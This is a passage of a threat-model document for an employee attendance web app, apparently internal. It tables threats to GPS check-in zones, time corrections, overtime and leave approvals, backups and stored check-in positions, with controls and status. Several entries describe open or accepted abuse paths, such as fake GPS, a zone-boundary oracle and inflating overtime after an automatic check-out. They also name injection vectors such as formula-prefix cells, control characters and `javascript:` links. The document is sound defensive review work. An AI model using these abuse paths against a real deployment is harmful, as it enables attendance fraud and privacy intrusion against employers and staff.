| T-73 | A restore goes wrong: live database, wrong or forged file, plaintext on disk | Medium | Restore decrypts and checks the file before it connects. It refuses a database that holds data unless `--force`, runs as one transaction, checks row counts against the manifest, and writes nothing to disk (CI-15). Routed: show the backup date, row counts and HR emails, then require typing `yes`; README must say to set `PGHOST`, `PGPORT`, `PGUSER` and `PGDATABASE`; `VERSION.txt` records `GITHUB_SHA`, which is the private repo's commit, not `CODE_REF`. |
| T-74 | A machine in the middle on the runner-to-pooler path | Low | `ssl: 'require'` does not verify the certificate. Supabase documents `verify-full` with its CA certificate. Switch after the first real run (already a `shortcut:` in lib.mjs). |

### 5.18 Location check-in and zones (step B: `check_in`, `ping_location`, `get_zones`, `upsert_zone`, `js/geo.js`, `js/checkin.js`)

**What is sent.** The device sends latitude, longitude and accuracy in metres, in the POST body of two RPCs:
- `check_in`: once, when the person checks in;
- `ping_location`: every 2 minutes (`PING_MS`), and only while the person is checked in, the page is visible, and they are not at lunch or checked out.

A hidden or closed page sends nothing. Supervisors and HR also read their device's position on the Zones page to fill a zone's centre. That position becomes the zone, which is a workplace and not a person.

**What is kept.** Since Spec N, the day's first check-in keeps its position for HR, for 90 days (5.29). Every other sent position is compared with the zone circles, then dropped. No table, error message, error detail or hint holds it (Z-06 scans every public and private table, the rate log included). What is kept in `checkins`:
- `in_zone_id`: the zone checked in from;
- `last_inside_at`, `first_out_at`: the last ping inside a zone, and the first ping outside since then;
- `auto_out`: whether the server checked the person out.

These are location-derived personal data at zone granularity: "inside zone X at 10:42".
- `get_checkins` hides `in_zone_id`, `last_inside_at` and `first_out_at` from everyone, supervisors and HR included.
- The person sees their own values in the `check_in` and `ping_location` replies.
- The daily backup saves every column (B-02), so the values stay in `monthly-` releases for up to 365 days (T-54).

**What the client decides.** Only the position and accuracy. The time, the date, the person and the zone come from the server:
- the check-in RPCs take no other argument (Z-05);
- `now()` stamps every time;
- the zone is found by the server among the zones that apply to the caller (Z-01);
- all five RPCs are `volatile`, so PostgREST accepts them only as POST, and a position never sits in a URL or an access log (Z-05).

| ID | Threat | Rating | Control and status |
|---|---|---|---|
| T-75 | **Fake position.** A fake-GPS app, browser devtools sensors or a direct RPC call claims a position inside a zone, or accuracy 0. | Medium | **Accepted, by design** (README "Check-in and zones: limits"). Nothing in a browser can prove a position. The zone check catches honest mistakes, not cheating. Limits: the minimum radius is 100 m and the maximum accepted accuracy 150 m (`private.max_accuracy()`); NaN, infinities and out-of-range values give `location_unclear` (Z-04). A supervisor's mark stays the record and can overwrite the automatic P. |
| T-76 | **Silence instead of leaving.** The person closes or hides the page, or blocks pings, so `ping_location` never sees them leave and there is no automatic check-out. | Low | **Accepted, by design.** Auto check-out is a convenience, not evidence. The day stays open until a manual check-out; supervisors see no `auto_out` and an open or late check-out. |
| T-77 | **Client-chosen time or date.** A request backdates a check-in or a check-out. | High if open | **Mitigated** (Z-05). The RPCs take no time, date, person or zone argument, and the server clock stamps everything. |
| T-78 | **Position kept or leaked.** A coordinate is stored in a table, the audit, the rate log, or an error the API returns. | High if open | **Mitigated in the database** (Z-06, plus Tester's "no coordinates are kept anywhere"). Since Spec N, one position a day is kept by design; 5.29 (T-146 to T-149) covers who reads it and how long it stays. **Not testable here: Supabase's own logs.** PostgREST sends the body as a bind parameter, and Postgres normally logs only the statement text on error, not the values. Platform check in section 6. In the browser, the last fix lives only in memory (`js/geo.js` returns it; `js/checkin.js` passes it to the RPC). It is not written to storage or the console. |
| T-79 | **Zone permission escalation.** A supervisor edits HR's or another supervisor's zone, picks the `everyone` scope, checks in at their own team zone (a zone at home), or an employee reads or writes zones. | High if open | **Mitigated** (Z-01, Z-02, and Tester's zones tests). The scope comes from the creator's role. Only HR or the creator may edit, and the scope never changes. A team zone applies only to the creator's team and stops applying when the creator is demoted or deactivated. |
| T-80 | **Direct table access.** anon or authenticated reads or writes `zones` or `checkins` through PostgREST, or calls `private.zones_for`, `position_ok` or `dist_m`. | High if open | **Mitigated** (Z-03, C-01). RLS is on with no policy, and there are no table grants. The only private functions a signed-in user can run are `can_see` and `my_id`. |
| T-81 | **Zone layout disclosure.** Another supervisor's team zone (perhaps a client site) is shown to a supervisor; employees learn where zones are. | Low | **Mitigated for supervisors** (Z-02: `get_zones` shows `everyone` zones and their own). An employee can still probe the boundary with `check_in`: `out_of_zone` versus success is an inside/outside oracle, and refused calls aren't rate-limited (R-07). Accepted: the zones are the employee's own workplaces. |
| T-82 | **Ping flood.** Pings use up the write budget, or a hostile client floods them. | Low | **Mitigated** (Z-07). `check_in` and `ping_location` share the per-user write budget of 30 a minute. The app pings every 2 minutes, so it uses 1 of 30. A flood only exhausts the caller's own budget. |

**Privacy notice for staff (the owner gives it before step B goes live).** Suggested wording. The owner should check it against their legal obligations (India's DPDP Act 2023 requires a notice for personal data). It names no person or email; add the HR contact when handing it out.

> **Location in the attendance app**
>
> When you check in, the app asks your phone or computer for its location. While you are checked in and the app is open on screen, it asks again every 2 minutes. It stops at lunch, after you check out, and whenever the app is closed or in the background.
>
> **Why:** to confirm you are at a work site (a circle of 100 m or more set by HR or your supervisor), and to check you out automatically if you leave one.
>
> **What we keep:** your check-in and check-out times, which work site you checked in at, the last time the app found you inside a site that day, and whether you were checked out automatically. **We do not keep your location.** It is compared with the site circles and then discarded, and it is never shown to anyone.
>
> **Who sees what:** you see your own times. Your supervisor and HR see your times and whether a check-out was automatic. They do not see where you were.
>
> **How long:** with your attendance records, as HR decides. Encrypted backups keep a copy for up to one year.
>
> **If you say no:** you can refuse the location permission. Self check-in then works only if you are allowed to work from home; otherwise your supervisor or HR marks your attendance by hand.
>
> **Questions or corrections:** contact HR.

### 5.19 Fixing check-in times (slice D: `correction_requests`, `request_correction`, `get_corrections`, `decide_correction`)

**The flow.** A person asks for one of their four times (check-in, lunch start, lunch end, check-out) on a day to change. The day can be up to 31 days back (`private.corr_days()`) and the time can't be in the future. HR decides (HR only since 2026-12-16; before, a supervisor decided for their team). An approval writes the time into `checkins` and leaves a `checkin_change` audit row with the old and new time. A forgotten weekday check-in also marks P when the day has no mark (T-04). The table is RPC-only: RLS is on, there is no policy and there are no grants.

| ID | Threat | Rating | Control and status |
|---|---|---|---|
| T-83 | **Self-approval.** Someone decides their own request, directly or through a second role. | High if open | **Mitigated** (K-03, plus Tester's tests). Nobody decides their own request, HR included; another HR must. A supervisor's own request goes to HR. Employees are refused before anything else. |
| T-84 | **Cross-team decision.** A supervisor decides for another team, for HR, or after the person moved or the supervisor was demoted. | High if open | **Mitigated** (K-03, Tester). "Their team" means `supervisor_id` today, and the role is read at the call. An outsider gets `forbidden` even for a decided request, never `already_decided`, so the state doesn't leak. |
| T-85 | **Forged request.** Extra keys aim it at another person's day, or pre-set `status`, `decided_by`, `new_time`, `id` or `created_at`. | High if open | **Mitigated** (K-01). Only `att_date`, `field`, `time` and `reason` are read. The person is the caller, the status is pending, and the time is built on the server from the India date and `HH:MM`. |
| T-86 | **Made-up times, approved by a colluding or careless supervisor.** A request can name any time on a day up to 31 days back, up to now. | Medium | **Accepted, insider rule** (like section 8, "Supervisors can rewrite their team's history"). The approver is the control. Every approval is audited with the old and new time and the request id, and HR sees it in `get_audit`. |
| T-87 | **Approval past the supervisor's 7-day window marks attendance.** T-04 marks P on an approved forgotten check-in, so a supervisor's approval could mark a team member present 8 to 31 days back. | Medium | **Fixed** (K-08). `decide_correction` is HR only since 2026-12-16, so a supervisor gets `forbidden`. |
| T-88 | **An approval that breaks the order** (check-in after lunch, check-out before check-in, lunch end without a start) half-applies. | Medium if open | **Mitigated** (K-04, plus Tester's order tests). The `checkins` check constraints refuse it, and the whole call rolls back: no time, no audit row, no mark, and the request stays pending. |
| T-89 | **The reason as a channel.** Control characters, newline, bidi or zero-width characters fake a second line ("Approved by HR") or reverse text in the supervisor's list. The same goes for the attendance note and a zone name. | Low | **Mitigated by T-04** (K-02). `private.plain()` refuses U+0001–U+001F, U+007F–U+009F, U+200B–U+200F, U+202A–U+202E, U+2060–U+2064, U+2066–U+2069 and U+FEFF on the reason, the note and the zone name, with `invalid_input`. The UI already writes all of them as text nodes, so there is no XSS. |
| T-90 | **The reason as personal data.** People explain late days with health or family details. The supervisor and HR read it, it is never deleted, and backups keep it up to 365 days. | Low | **Partly mitigated.** Visibility follows `can_see` (K-07): the person, their supervisor today, HR. Recommended: the same "no medical details" hint the note field has (T-40), next to the reason field. |
| T-91 | **Request spam.** A person files many requests to flood their supervisor's list. | Low | **Bounded.** At most one pending request per day and field (4 × 32), plus the write budget of 30 a minute (K-05). After a rejection the same field can be asked again, still within the budget. |
| T-92 | **Direct access.** anon or a signed-in role reads or writes `correction_requests` through PostgREST, or calls the RPCs or `private.correction_json` as anon. | High if open | **Mitigated** (K-06, C-01, Z-03's list of private functions a signed-in user may call). |
| T-93 | **The request id as an oracle.** `decide_correction` gives `invalid_input` for an unknown id and `forbidden` for another team's, so a supervisor learns how many requests exist. | Info | **Accepted.** The ids are sequential anyway, and nothing about the request is revealed. |

### 5.20 Holidays (slice F: `holidays`, `get_holidays`, `upsert_holiday`, `delete_holiday`, `private.is_off_day`)

A holiday works like a Sunday. `private.is_off_day(d)` is the one test that `check_in`, `decide_correction` and `get_comp_off` use. Only HR writes the list; every linked person reads it through `get_holidays`.

| ID | Threat | Rating | Control and status |
|---|---|---|---|
| T-94 | **Someone other than HR changes holidays**: a supervisor, an employee, an HR since demoted, anon. | Medium if open | **Mitigated** (HD-01 and Tester's tests). The role is read at each call from `profiles`. The created-by person and time come from the server, whatever the payload says. There is no direct table access. |
| T-95 | **Comp-off moves after the fact.** Adding a holiday up to a year back gives everyone with a P or OD that day a comp-off; removing one takes it back, and can leave a used comp-off negative. | Low | **Accepted, HR insider rule.** Every add, rename and delete leaves a `holiday_change` audit row. The spec's warning shows HR how many P and OD marks the day holds before confirming. |
| T-96 | **A UTC date in place of the India date**, so a check-in just after midnight India time lands on the wrong side of a holiday. | Medium if open | **Mitigated** (HD-02). Every rule uses `private.today()` and the stored India `att_date`. |
| T-97 | **The holiday name as a channel** (control or direction characters, over-long). | Low | **Mitigated:** `private.plain`, 1 to 60 characters, and the table's own check (Tester). |
| T-98 | **A supervisor marks P on a holiday to earn their team comp-off.** | Low | **Accepted:** the same power they already have on Sundays, inside their 7-day window, and audited. |

### 5.21 Work rules (slice I: `work_rules`, `get_work_rules`, `set_work_rules`)

The working-day rules (start time, grace minutes, full day, lunch) are stored by the date they start. Each screen works out a day's hours from the rule in force that day; nothing derived is stored. Only HR sets them, from today (India date) on; everyone signed in reads them.

| ID | Threat | Rating | Control and status |
|---|---|---|---|
| T-99 | **Someone other than HR changes the rules**: an employee, a supervisor, an HR since demoted, a deactivated or unknown user, anon. | Medium if open | **Mitigated** (WR-01). `private.require_hr()` reads the role at each call. anon can't call either RPC. |
| T-100 | **History is rewritten.** A rule dated in the past changes how earlier days count (late, short day). | Medium if open | **Mitigated** (WR-02). A date before today on the India date gives `rules_past`, including just after midnight in India, while it is still the day before in UTC. The seed rule can't be edited. |
| T-101 | **A date that isn't a date.** Postgres also reads `today`, `tomorrow`, `infinity`, `20261220`, padded values and a date with a time as dates. `today` and `tomorrow` use the session's UTC date. With no delete RPC, an `infinity` rule could never be removed. | Low | **OPEN (WR-02 fails).** Fix: check `effective_from` against `^\d{4}-\d{2}-\d{2}$` before the cast, as `request_correction` and `upsert_holiday` do. The screens compare dates as strings, so an `infinity` row never applies and breaks no screen, but it would sit in HR's list forever. |
| T-102 | **Changes without a trace.** | Medium if open | **Mitigated** (WR-03). Every accepted save writes one `rules_change` row: the HR who made it, the start date, and the old and new values. `updated_by` and `updated_at` come from the server. |
| T-103 | **A rule for today changes today's count after people checked in.** | Low | **Accepted.** It is HR's own decision, it is audited, and the hours are recomputed, not stored. |
| T-104 | **Direct access, or flooding.** | Low | **Mitigated** (WR-04). RLS is on with no policy and no grants. Saves use the write budget, reads the read budget. `get_work_rules` shows `updated_by`, an HR profile id, to everyone: Info, since an id gives no access on its own. |

### 5.22 Overtime and OD requests (slice O: `overtime_requests`, `od_requests`, `request_overtime`, `decide_overtime`, `request_od`, `decide_od`, `private.comp_off_earned`)

Slice L (comp-off requests for extra hours) was retired before it went live; T-105 to T-110 went with it and aren't reused. Comp-off is now earned, never asked for: a worked mark on a company holiday (everyone) or a Sunday (labourers, from `private.sunday_rule_from()`), plus 1 day per 8 hours of approved overtime for labourers, plus HR's CO adjustments. A supervisor decides overtime and OD for their team within 7 days; HR for anyone; nobody their own. An approved OD lets the person check in outside the zones that day.

| ID | Threat | Rating | Control and status |
|---|---|---|---|
| T-117 | **Overtime that never happened earns comp-off.** `request_overtime` took any times, with no look at the day's check-in. | High | **Fixed** (OT-01). `private.check_overtime`, run at request and again at approval: no off days (`off_day`), labourers only (`forbidden`), a check-in that day, a start at or after 18:00 and after the check-in, and an end by the person's own check-out (`overtime_outside`). One waiting or approved entry per day (`overlap`); today's entry can't end after now. `overtime_json` shows the approver the day's check-in, check-out and `auto_out`. |
| T-132 | **A zone-exit automatic check-out lifts the limit to 23:59.** `ping_location` sets `auto_out` when someone walks out of the zone, stamped at the last time inside, and `check_overtime` treats every `auto_out` like the 18:00 one. Someone who left the site at 18:30 can claim 18:00 to 23:59: about 6 hours a day, 1 comp-off day per 2 such days. | Medium | **OPEN (OT-02 fails: 1 day from two evenings with 30 minutes each).** Fix in `private.check_overtime`: lift the end limit only for the 18:00 stamp (`auto_out and v_out = private.auto_out_min()`); otherwise the entry ends by `check_out`. A stand-in fix makes OT-01 and OT-02 pass. |
| T-133 | **The 18:00 automatic check-out allows 18:00 to 23:59 with no evidence.** Someone who left at 17:00 without checking out (no zone, or the page hidden so pings stopped) gets the 18:00 stamp, and the rule allows the whole evening. Repeated just under the limits, 6 hours a day, it earns about 3 comp-off days a week. | Medium | **Accepted by the rule (master, 22:50); the owner's call.** The supervisor's approval is the only control. They see `auto_out` and the check-in time, and the entry must still be asked for each day. Options: cap overtime at `last_inside_at` for people a zone applies to, or cap the minutes per day or week. |
| T-134 | **Changes after approval.** An approved entry isn't checked again when HR later approves a time fix that moves the check-out earlier. The overtime still counts. `comp_off_earned` also reads the *current* `worker_type`, so changing a person's type re-rates all their past Sundays and overtime, both ways. | Low | **Accepted.** Both need HR and are audited (`checkin_change`, `profile_change`). Switching someone to labourer only for an approval gains nothing: switched back to staff, their overtime stops counting. |
| T-118 | **One supervisor asks for and approves an OD.** `request_od` lets a supervisor ask for their team member, and `decide_od` lets the same supervisor approve it (`check_team_decider` only refuses the person themselves). The approved OD switches off the zone check that day (`private.on_od`). | Low | **Accepted (the owner's rule).** It adds no marking power: the supervisor can already mark OD in `save_day`. `requested_by` and `decided_by` are both stored, so HR can see it. No OD on an off day (`off_day`, at request and approval), so OD never earns comp-off. |
| T-119 | **Who decides; forged keys; direct access.** | High if open | **Mitigated** (Tester). Overtime and OD use `check_team_decider` (own: `forbidden`; other team: `forbidden`; more than 7 days back: `date_locked`); both tables have RLS on, no policy and no grants; `employee_id` in `request_od` is only honoured for the caller's own team; every write uses the write budget and `plain` for `place`, `reason` and `note`. |

### 5.23 Leave requests (slice G: `leave_requests`, `request_leave`, `get_leave_requests`, `decide_leave`, `cancel_leave`)

A person asks for CL, SL, HL, LOP or CO, from 7 days back to 90 ahead, over at most 31 days. HR decides (HR only since 2026-12-16). Approval writes the code, as HR, on each working day that has no mark, or over the nightly job's automatic A. Sundays and holidays in the range stay HOL and cost no balance. The owner can cancel while the request is waiting.

| ID | Threat | Rating | Control and status |
|---|---|---|---|
| T-111 | **Marking yourself present through leave**: a request for P, OD, HOL, A, WFH or a look-alike code; someone else's days; a status already set. | High if open | **Mitigated** (LV-01, Tester). Only the five leave codes are accepted. The person is the caller and the status is pending. |
| T-112 | **Who decides or cancels**: own request, a supervisor or employee, twice, cancelling someone else's request or an approved one. | High if open | **Mitigated** (LV-02, Tester). HR only; nobody decides their own. Refusals leave requests, marks and audit unchanged. |
| T-113 | **CO leave beyond the real balance.** | Medium if open | **Mitigated** (Tester). `comp_off_left` = `comp_off_earned` − `comp_off_used`, the same functions `get_comp_off` shows, so the rule exists once; a request beyond it, counting the caller's other waiting CO requests, is `no_comp_off`, and approval checks again. Earning is now slice O's rule (5.22), so T-117 decides what the balance can be inflated by. |
| T-114 | **Overwriting marks.** | High if open | **Mitigated** (Tester). Approval never overwrites: off days and marked days come back as `skipped`. |
| T-115 | **The reason as personal data.** Sick-leave reasons hold health details. | Low | As T-90: plain text, visible to the person, their supervisor and HR, kept in backups. Add the "no medical details" hint. |
| T-116 | **Direct access; reaching the helpers; flooding.** | High if open | **Mitigated** (LV-04). No grants, checked one column at a time. anon calls nothing. `comp_off_left`, `leave_days` and `leave_json` aren't callable. No email in the list. All four RPCs use the rate budgets. |

### 5.24 Leave balance, adjustments, permissions, policies and the nightly job (slice P)

| ID | Threat | Rating | Control and status |
|---|---|---|---|
| T-120 | **HR adjusts their own balance.** | Medium if open | **Mitigated.** `adjust_leave` refuses `employee_id` = the caller (`forbidden`), is HR only, plain reason, audited as `leave_adjust`. Two HRs can adjust each other: accepted, audited. |
| T-121 | **Reading someone else's balance.** | High if open | **Mitigated.** `get_leave_balance` and `get_comp_off` use `can_see`: own, a supervisor's team, HR all; anyone else is `forbidden`. |
| T-122 | **Permissions as a back door** (short time off in hours; an approved one also lifts the zone check during its window). | Medium if open | **Mitigated** (Tester). HR decides, never their own; the caller's own request only; `permission_too_long`; `decide_permission` refuses `off_day`. |
| T-123 | **Policy text as a phishing page.** HR's text is shown to everyone. | Low | **Mitigated.** `save_policy` is HR only, audited, plain text apart from line breaks, at most 20,000 characters; `js/policies.js` shows it with `textContent`, so a link or markup stays text. |
| T-124 | **The nightly job called by a user, or writing over people's marks.** | High if open | **Mitigated.** `private.auto_absent` and `private.auto_checkout` are not executable by `authenticated` or `anon` (catalog check). The job only inserts (`on conflict do nothing`), from `private.p_live_from()`, for people on the books. Its marks have `marked_by` null and a fixed note, which is how approvals recognise them (`private.is_auto_absent`); a person's note can't fake that, because `marked_by` is never null for a person's mark. |

### 5.25 Attendance history (slice Q: `get_history`)

| ID | Threat | Rating | Control and status |
|---|---|---|---|
| T-125 | **One person reading another's days.** | High if open | **Mitigated.** `p_person` outside `can_see` is `forbidden`; left out, the rows are only the people `can_see` allows; everyone at most 31 days, one person at most 366. `marked_by_name` is HR's only. The profile fields it returns (phone, doj) are the ones `profiles` already shows the same people under RLS. |

### 5.26 Holiday work requests and Sunday check-in (slice HW: `holiday_work_requests`, `get_holiday_work_requests`, `decide_holiday_work`; `check_in`, `upsert_holiday`, `delete_holiday`)

| ID | Threat | Rating | Control and status |
|---|---|---|---|
| T-126 | **Comp-off from a check-in on an off day without HR.** | High if open | **Mitigated.** A check-in (or an approved fix that adds one) on a Sunday or holiday writes no P; it creates one request per person and day, and only HR's approval writes P. Supervisors can't mark Sundays or holidays (`save_day`: `off_day`) and can't set HOL, WFH or leave codes (`code_not_allowed`). Staff can't check in on a Sunday (`sunday_closed`, also on a time fix). |
| T-127 | **Seeing or deciding others' holiday work.** | High if open | **Mitigated.** HR sees all; everyone else, supervisors included, only their own. HR decides, never their own; a rejection needs a plain reason. |
| T-128 | **A past holiday added late keeps a supervisor's P, and that P then earns comp-off without a holiday-work request.** `upsert_holiday` sends to HR only the check-in's own P (marked by the person); a P a supervisor set stays, per the master's ruling. | Low | **Accepted.** Only HR adds holidays, and the change is audited. HR can check the day in the grid before adding a past holiday. |

### 5.27 Full export and people import (slices N and H: `export_all`, `import_employees`)

| ID | Threat | Rating | Control and status |
|---|---|---|---|
| T-129 | **Export for anyone but HR, or without a trace.** | High if open | **Mitigated** (Tester). `require_hr` first; every call writes an `export_all` audit row with the row counts; it has the read budget; `profiles.user_id` is left out. |
| T-130 | **The import changes roles, links or more than one batch's worth.** | High if open | **Mitigated** (Tester). Only the listed keys pass (`role`, `active`, `supervisor_id`, `user_id` can't be set); all or nothing; at most `max_rows()`; `worker_type` must be `staff` or `labour`. |
| T-131 | **Formula cells.** The import refuses a name or department that starts with `=`, `+`, `-` or `@`, but not an `emp_code`. | Info | **Accepted.** CSV writers prefix such cells with `'` (`js/report.js`) and the .xlsx writer writes inline strings, so nothing runs as a formula. |

### 5.28 Daily backup to Google Drive (`scripts/backup/drive-backup.gs`, `appsscript.json`, `backup_page`, `backup_done`, S-15)

**The flow.** An Apps Script in the owner's Google account runs daily between 01:00 and 02:00 India time.
1. It calls the anon-callable SECURITY DEFINER RPC `backup_page(p_key, …)`: first for the manifest, then for each table page by page.
2. It writes one gzipped JSON file a day into a Drive folder it created itself. It keeps 30 daily files, plus the 1st of each month for 12 months.
3. It records the run with `backup_done`, which `get_job_health` reports as late after 26 h.

The key is 32 random bytes. The owner makes it with `private.new_backup_key()` in the SQL Editor. The database keeps only its SHA-256 hash in `private.backup_keys`, and the key itself lives in Script Properties and the owner's password manager. There is no extra encryption in Drive, by the owner's decision (T-140).

**Status (2026-12-22):**
- The script, manifest, README and restore are checked by CI-14, CI-14a, CI-14b, CI-02c, CI-15, CI-15b and CI-15c.
- The database side (5ce2f8a, 42d2ecb) was reviewed in S-15; its DB test is A-01.

| ID | Threat | Rating | Control and status |
|---|---|---|---|
| T-135 | **The backup key leaks.** With the public anon key it reads every table: emails, phones, GPS check-ins and the audit. | Medium | A random 256-bit key, stored hashed. It is never in the repo, chat or a URL, and running `new_backup_key()` again rotates it. The script and folder are never shared. CI-14: no secret in either file, and the key only as `p_key`. |
| T-136 | **The key or data reaches a log.** Supabase's API logs keep the URL, and Google emails a failed run's error text. | Low | **Mitigated** (CI-14). Every call is a POST with the key in the JSON body. Nothing is logged. An error carries only the function, the HTTP code, row counts, or a bare `[a-z0-9_]` database code; the reply body is never read before a 200. |
| T-137 | **Wrong-key floods** block the nightly run or fill `rate_log`. | Medium if open | **Pending the schema review.** The key is checked first, and a wrong key gets `forbidden` and writes nothing. Only right-key calls count toward the global rate limit. A 256-bit key can't be guessed, so a wrong-key limit isn't needed. |
| T-138 | **A missing hash matches.** No key row, or a null compare (`is not distinct from`), lets any `p_key` through. | High if open | **Pending.** Compare with `=` against an existing row, and refuse when there is none. Needs a test: no row plus any key, and a null key, are both refused. |
| T-139 | **`backup_page` reaches other tables:** `private.*`, `backup_keys`, `rate_log`, or an injected name. | High if open | **Pending.** Match `p_table` against a fixed list (the backup TABLES), build the query with `format('%I')`, and page with keyset paging. `new_backup_key` stays in `private` with no anon or authenticated grant, and refuses a signed-in session. |
| T-140 | **The owner's Google account or the script is taken over:** files read or deleted, or the script edited to send the key elsewhere. | Medium, accepted | No extra encryption: the same account already opens the app as HR. Controls: 2-step verification, never sharing the folder or adding editors to the script, `drive.file` only, and no libraries or web app (CI-14). **Fixed** (5eca431, CI-14b): `urlFetchWhitelist` is the Supabase host only. |
| T-141 | **No single snapshot.** Pages are read over minutes, so a child row can name a parent created after the parent table was read. | Medium | The script throws when a count differs from the manifest. **Fixed** (236cb9b): the manifest goes child-first, so parents are read last (nothing is hard-deleted); the restore stays parent-first and checks counts in one transaction. |
| T-142 | **A restore that fails or is fooled.** | Medium (availability) | **Mitigated** (13c1b91; CI-15, CI-15b, CI-15c; Tester's round trip in PGlite). `restore.mjs` checks the whole day folder in memory first: the format, the manifest's tables against its own `TABLES`, every part, the counts and each row's columns. Every table name in its SQL comes from `TABLES`, and values go in as parameters. It shows a summary and asks for yes before it connects. The URL is typed at a hidden prompt and never stored or printed, and `user_id` is cleared so people re-link. **Owner's list:** a real drill into a spare free project before real staff start. |
| T-143 | **Scopes broader than needed.** | Low | **Mitigated** (CI-14). Exactly `drive.file`, `script.external_request` and `script.scriptapp`; Drive is the only advanced service, and there are no libraries, web app or API executable. |
| T-144 | **The old `backup_reader` login** survives the switch. | Low | **Fixed** (13c1b91, 198ed57; B-01 to B-03). A new database never has the role. Where it exists, every `schema.sql` run sets `nologin password null` and revokes all its grants on public's tables and on schema public. BYPASSRLS stays, but does nothing without a login or grants. The owner deletes the GitHub secret. |
| T-145 | **A forged `backup_done`** makes job health show green while nothing is saved. | Low | **Pending.** The same key check as `backup_page`, and the script calls it only after the file is created. |

### 5.29 Check-in positions and Google Maps links (Spec N: `public.checkins` `in_lat`, `in_lng`, `in_accuracy_m`; `js/geo.js` `parseMapsText`, `mapsUrl`; `js/dom.js` `mapsLink`)

**What changes.** Until Spec N no position was kept (T-78). Now one is kept per person and day:
- the position the phone sent at the day's first check-in, if it is usable, in three nullable columns on `public.checkins`;
- for every role, WFH, OD and permission check-ins included, so a WFH row holds the person's home;
- read only by HR (the owner too), through the RPCs that already show check-in times: for everyone else the keys are absent (`private.position_json`, `private.position_keys`);
- erased by `private.night_close()` once the day is more than `private.position_days()` (90) old; the times stay.

Pings, a later ON and check-out still compare and drop. The Drive backup carries the columns (N9), so a position lives in a backup for up to 12 months; `export_all` still leaves `checkins` out. HR opens a position as a Google Maps link. The app has no Maps API, key or script.

**Status (2026-12-28):**
- The frontend (39fb341, then bef9003, 5105226, d969c54, a2f2c28) is reviewed: FM-01 to FM-04 pass.
- The backend is debf9ee. NP-01 to NP-05 pass on it and catch six planted faults.
- The privacy notice draft is ba6cca4 (`docs/privacy-notice.md`).

| ID | Threat | Rating | Control and status |
|---|---|---|---|
| T-146 | **A position read by someone not HR:** a supervisor (team views, overtime and holiday-work rows), the person themself, another employee, or anon. | Medium if open | **Mitigated** (debf9ee; NP-01, NP-05). Every reply that carries check-in rows or times drops `position_keys()` and adds `position_json()`, which is `{}` for any role but `hr`. NP-01 scans every check-in reader as each role for the keys and the values. NP-05 checks the gate for every profile, and fails if any function other than the gate, the erase and `check_in` names the columns, or turns a check-in row into JSON without dropping the keys. Table grants are unchanged: clients have no SELECT on `checkins`. |
| T-147 | **A position copied elsewhere:** the audit, the rate log, a correction, an export, a notification, or an error's text, detail or hint. | Medium if open | **Mitigated** (debf9ee; NP-02, Z-06). After a check-in, a correction decided by HR and an HR mark of the same day, no table but `checkins`' three columns holds the digits, and `export_all`, `get_audit` and `get_corrections` return none. The app has no notification table or e-mail path. |
| T-148 | **Kept too long.** | Low | **Mitigated** (debf9ee; NP-03). `night_close` erases rows over 90 days old, keeps the times, leaves an 89-day row alone, and is idempotent. A restore from an old backup brings old positions back, and the next `night_close` erases them again. **Accepted:** Drive backups keep positions for up to 12 months; the privacy notice says so, and 5.28 covers access to the backups. |
| T-149 | **More than the first position kept:** a ping, a later ON or a check-out stores or replaces one. | Low | **Mitigated** (debf9ee; NP-04, Z-06). The first check-in's values stay as they were, and the later digits appear nowhere in `checkins`. |
| T-150 | **A long paste freezes the zone screen.** The plain-numbers pattern backtracks on long runs of spaces: 30,000 spaces take about 1.5 s, and `#zone-paste` has no `maxlength`. | Low | **Fixed** (bef9003; FM-04). One separator pattern, a `MAX_PASTE` (4000) cap checked before any pattern runs, and a matching `maxlength` on `#zone-paste`. |
| T-151 | **A link built from data:** a tampered reply or row turns the Maps address into `javascript:`, another site, or HTML. | Medium if open | **Clear** (FM-01, FM-03, F-04). `mapsUrl` returns the one `https://www.google.com/maps/search/?api=1&query=<lat>,<lng>` form only for finite numbers on the globe. It uses `Number.isFinite`, so strings, objects and BigInt give `''`. `mapsLink` sets `href` only from it, with `rel="noopener noreferrer"`, `target="_blank"` and `textContent`. It is the only new-tab link in the app, and no HTML sink exists. A value that is not a usable number shows no link. |
| T-152 | **A pasted link fetched or opened** (SSRF, tracking, a drive-by page). | Medium if open | **Clear** (FM-02). `parseMapsText` reads the text with patterns and `URL` only. With fetch, XHR, Image, WebSocket, EventSource and `open` trapped, no input calls any of them, and `js/geo.js` and `js/zones.js` hold no network or navigation call. Short links fill in nothing. Only the two numbers reach the form, as `String(number)`. **Info:** the host check also accepts look-alike hosts such as `google.evil.com`. This is harmless, because nothing is fetched and only numbers on the globe are taken. |
| T-153 | **Opening a link tells Google the point.** | Low | **Accepted.** It is HR's choice per click, and the privacy notice says so. `noreferrer` keeps the app's address out of the request. |

### 5.30 The map inside the app, supervisors' positions, and zone delete by emailed code (Spec O, with the pg_net fast path)

**What changes.**
- **The map.** The Zones and History screens (HR and supervisors) show an OpenStreetMap map, drawn by Leaflet 1.9.4. Leaflet is kept in `vendor/leaflet-1.9.4/` and loaded only when one of those screens opens. The CSP adds `https://tile.openstreetmap.org` to `img-src`, and nothing else.
- **Positions (O7).** A supervisor now sees their own team's saved check-in positions, through the same `private.position_json` gate as HR.
- **Deleting a zone (O12 to O16).** Deleting is soft, and it takes two steps:
  1. `zone_delete_start` queues a 6-digit code to the person's own sign-in address.
  2. `zone_delete_finish` deletes only with that code.

  The owner's Apps Script collects the queued emails every minute through a new anon RPC, `mail_take(p_key)`, using the backup key, and sends them with MailApp.

**Status (2026-12-28):** the tests were written first:
- **Database:** O-01 to O-11 (`security/db.attack.test.js`). Each is todo until its RPCs exist. On my stand-in they caught 18 of 19 planted faults; the miss, another person's code for the *same* zone, is now its own case in O-01.
  All pass on the backend's committed code: O7 in d5dc108; zone delete, with wrong codes returned (contract 4ebbfdc), in a4ea000.
- **Page:** OM-01 to OM-03.
- **Spec N tests:** NP-01 and NP-05 follow O7 once it is in.
- **A-01:** allows `mail_take` as the third anon call, behind the key.
- **Privacy notice:** 834574e.
- **Formal review** of the commits: in REVIEW.md, when the master forwards the ids.

| ID | Threat | Rating | Control and status |
|---|---|---|---|
| T-154 | **The tile server learns where staff work.** OSM sees each viewer's IP address and the area they look at, which covers zone areas and, on History, the area of saved check-in positions. | Low | **Accepted** (owner, Spec O). The map shows only on Zones and History, for HR and supervisors. The tile request carries only the origin as referrer; the page keeps `no-referrer`. The privacy notice says so (834574e). |
